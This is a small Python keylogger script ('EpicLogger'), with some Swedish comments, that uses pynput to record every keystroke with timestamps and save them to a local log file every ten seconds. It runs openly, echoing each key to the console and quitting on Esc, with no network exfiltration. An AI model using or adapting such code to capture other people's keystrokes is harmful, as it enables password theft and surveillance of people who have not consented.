import threading
import sys
from datetime import datetime
from pathlib import Path

from pynput import keyboard

LOGFILE = Path(__file__).with_name("log.log")
SAVE_INTERVAL = 10  # Seconds between saving the buffer to disk

buffer = []                  # tryck som väntar på att sparas
lock = threading.Lock()      # skyddar buffern, eftersom två trådar använder den
stop_event = threading.Event()

RED = "\033[91m"
GREEN = "\033[92m"
RESET = "\033[0m"

BANNER = r"""                         
      ..      .                      .                ..   
   x88f` `..x88. .>                 @88>             888B. 
 :8888   xf`*8888%   .d``           %8P             48888E 
:8888f .888  `"`     @8Ne.   .u      .          .   '8888' 
88888' X8888. >"8x   %8888:u@88N   .@88u   .udR88N   Y88F  
88888  ?88888< 888>   `888I  888. ''888E` <888'888k  '88   
88888   "88888 "8%     888I  888I   888E  9888 'Y"    8F   
88888 '  `8888>        888I  888I   888E  9888        4    
`8888> %  X88!       uW888L  888'   888E  9888        .    
 `888X  `~""`   :   '*88888Nu88P    888&  ?8888u../  u8N.  
   "88k.      .~    ~ '88888F`      R888"  "8888P'  "*88%  
     `""*==~~`         888 ^         ""      "P'      ""   
                       *8E                                 
                       '8>                                 
                        "                                                                                 
"""

if sys.platform == "win32":
    import os
    os.system("")  # trick som aktiverar ANSI-stöd i cmd/PowerShell

def save_buffer():
    """writes the buffer to disk and clears it"""
    with lock:
        if not buffer:
            return
        lines = buffer[:]
        buffer.clear()
    with open(LOGFILE, "a", encoding="utf-8") as f:
        f.writelines(lines)


def saver_loop():
    """Runs in the background and saves the buffer to disk every {SAVE_INTERVAL} seconds."""
    # wait() returnerar True direkt när stop_event sätts, annars efter timeout
    while not stop_event.wait(SAVE_INTERVAL):
        save_buffer()


def on_press(key):
    if hasattr(key, "char") and key.char is not None:
        name = key.char
    else:
        name = str(key)

    print(f"Pressed: {name}")

    tid = datetime.now().strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
    with lock:
        buffer.append(f"{tid}  {name}\n")


def on_release(key):
    if key == keyboard.Key.esc:
        print("Avslutar...")
        return False

print(f"{RED}{BANNER}{RESET}")
print(f"{GREEN}EpicLogger now running... (Esc to quit).")
print(f"Saves to {LOGFILE} every {SAVE_INTERVAL} seconds.{RESET}")

saver = threading.Thread(target=saver_loop, daemon=True)
saver.start()

try:
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
except KeyboardInterrupt:
    pass
finally:
    stop_event.set()   # stoppa bakgrundstråden
    saver.join()
    save_buffer()      # spara sådant som ännu inte hunnit sparas
    print("Saved to log file. Exiting.")